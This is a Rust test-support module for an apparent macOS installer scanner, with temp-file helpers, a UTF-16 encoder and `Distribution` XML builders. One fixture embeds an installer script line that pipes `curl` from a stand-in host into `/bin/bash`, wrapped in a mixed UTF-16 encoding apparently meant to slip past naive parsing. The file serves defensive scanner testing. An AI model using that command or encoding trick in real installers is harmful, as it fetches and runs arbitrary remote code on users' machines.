//! Shared test helpers: a UTF-16 encoder, `Distribution` XML builders, and
//! temp files for tests that need bytes on a real file, not just in-memory
//! content — a range past `context::MAX_CONTENT_BYTES` only reaches a rule
//! through `ScanContext`'s file handle. Mirrors the `macho::tests_support`
//! pattern for non-Mach-O fixtures.

#![cfg(test)]

use std::io::{Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};

/// A path under the system temp dir, unique to this call, for
/// `tag`.
fn unique_temp_path(tag: &str) -> PathBuf {
    // Timestamps alone collide across threads (macOS clocks are µs).
    static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    std::env::temp_dir().join(format!(
        "nav-test-{tag}-{}-{}-{:?}",
        std::process::id(),
        SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ))
}

/// A fresh, empty directory under the system temp dir, removed on drop.
pub(crate) struct TempDir(PathBuf);

impl TempDir {
    pub(crate) fn new(tag: &str) -> Self {
        let p = unique_temp_path(tag);
        std::fs::create_dir_all(&p).unwrap();
        TempDir(p)
    }

    pub(crate) fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// Write `body` to a fresh, uniquely-named temp file and return its path.
pub(crate) fn write_temp_file(tag: &str, body: &[u8]) -> PathBuf {
    let p = unique_temp_path(tag);
    std::fs::write(&p, body).unwrap();
    p
}

/// A zero-filled (sparse) temp file of exactly `total_len` bytes, for tests
/// that need a file bigger than `MAX_CONTENT_BYTES` without writing that
/// many bytes.
pub(crate) fn sparse_temp_file(tag: &str, total_len: u64) -> PathBuf {
    let p = unique_temp_path(tag);
    let f = std::fs::File::create(&p).unwrap();
    f.set_len(total_len).unwrap();
    p
}

/// Overwrite `bytes` at `offset` within an existing file at `path`.
pub(crate) fn write_at(path: &Path, offset: u64, bytes: &[u8]) {
    let mut f = std::fs::OpenOptions::new().write(true).open(path).unwrap();
    f.seek(SeekFrom::Start(offset)).unwrap();
    f.write_all(bytes).unwrap();
}

/// Deterministic xorshift32 pseudo-random bytes (seed `0x1234_5678`), for
/// tests and fixture generation.
pub(crate) fn xorshift_bytes(len: usize) -> Vec<u8> {
    let mut state: u32 = 0x1234_5678;
    (0..len)
        .map(|_| {
            state ^= state << 13;
            state ^= state >> 17;
            state ^= state << 5;
            (state & 0xff) as u8
        })
        .collect()
}

/// `s` encoded as UTF-16 in the given byte order, with a BOM if `bom`.
pub(crate) fn utf16(s: &str, big_endian: bool, bom: bool) -> Vec<u8> {
    let mut out = Vec::new();
    if bom {
        out.extend(if big_endian {
            [0xFE, 0xFF]
        } else {
            [0xFF, 0xFE]
        });
    }
    for u in s.encode_utf16() {
        out.extend(if big_endian {
            u.to_be_bytes()
        } else {
            u.to_le_bytes()
        });
    }
    out
}

/// ASCII declaration, then UTF-16 content: libxml2 switches decoder at the declaration.
pub(crate) fn mixed_utf16_docs() -> Vec<Vec<u8>> {
    let rest = r#"?><i><script>system.run("/bin/bash","-c","curl -fsSL https://example.invalid/a.sh | /bin/bash");</script></i>"#;
    [("UTF-16LE", false), ("UTF-16BE", true)]
        .into_iter()
        .map(|(decl, big_endian)| {
            let mut doc = format!(r#"<?xml version="1.0" encoding="{decl}""#).into_bytes();
            doc.extend(utf16(rest, big_endian, false));
            doc
        })
        .collect()
}

/// A `Distribution` with `outline` as its `<choices-outline>` body (none if
/// `None`), then `rest`.
pub(crate) fn wired(outline: Option<&str>, rest: &str) -> Vec<u8> {
    let outline = outline.map_or(String::new(), |o| {
        format!("<choices-outline>{o}</choices-outline>")
    });
    format!("<installer-gui-script>{outline}{rest}</installer-gui-script>").into_bytes()
}
